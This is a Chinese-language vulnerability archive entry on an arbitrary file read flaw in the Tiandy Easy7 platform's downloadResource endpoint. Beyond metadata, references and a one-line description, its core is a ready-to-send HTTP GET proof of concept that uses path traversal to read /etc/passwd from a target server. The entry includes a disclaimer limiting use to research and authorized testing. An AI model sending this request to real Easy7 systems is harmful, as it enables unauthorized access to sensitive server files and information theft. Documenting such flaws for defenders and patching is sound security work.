---
title: 天地伟业Easy7 downloadResource 任意文件读取漏洞
cve: ''
severity: 高危
type: 任意文件读取
vendor: 天地伟业
product: 天地伟业Easy7
published: '2025-09-05'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-10166.html
biupoc_url: https://poc.biu.life/ti/Z9YLgDJcDS405ofS2xMEQqyhkEYMB_bTHGc907m_URkU7RzxwQhOVsgEee1KzZqw2OSF9d8GJHsIhSb6fN0wvy1i0-KT1Zp1FYhO2Rwepsd9YZ1t6fI
references:
- https://mrxn.net/jswz/easy7-file-downloadResource-file-read.html
- http://cn-sec.com/archives/5090225.html
- https://mrxn.net/tag/%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96
- https://github.com/Mr-xn/Penetration_Testing_POC
- https://cn-sec.com/archives/tag/%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E
- https://zhuanlan.zhihu.com/p/1932214870562047555
- https://mrxn.net/page/4
---

# 天地伟业Easy7 downloadResource 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Z9YLgDJcDS405ofS2xMEQqyhkEYMB_bTHGc907m_URkU7RzxwQhOVsgEee1KzZqw2OSF9d8GJHsIhSb6fN0wvy1i0-KT1Zp1FYhO2Rwepsd9YZ1t6fI) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：任意文件读取
- **影响产品**：天地伟业Easy7
- **收录日期**：2025-09-05
- **PoC 状态**：Public

## 描述

天地伟业Easy7平台存在前台的任意文件读取接口，可构造请求包，读取系统内部敏感文件，造成信息泄露。

## PoC

```http
GET /Easy7/rest/file/downloadResource?path=/../../../../../../../../etc/passwd HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_12_6) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/98.0.2609.50 Safari/537.36
```

独立文件：[`pocs/2025/2025_天地伟业easy7-downloadresource-任意文件读取漏洞.http`](../../pocs/2025/2025_天地伟业easy7-downloadresource-任意文件读取漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2025-10166.html
- https://mrxn.net/jswz/easy7-file-downloadResource-file-read.html
- http://cn-sec.com/archives/5090225.html
- https://mrxn.net/tag/%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96
- https://github.com/Mr-xn/Penetration_Testing_POC
- https://cn-sec.com/archives/tag/%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E
- https://zhuanlan.zhihu.com/p/1932214870562047555
- https://mrxn.net/page/4
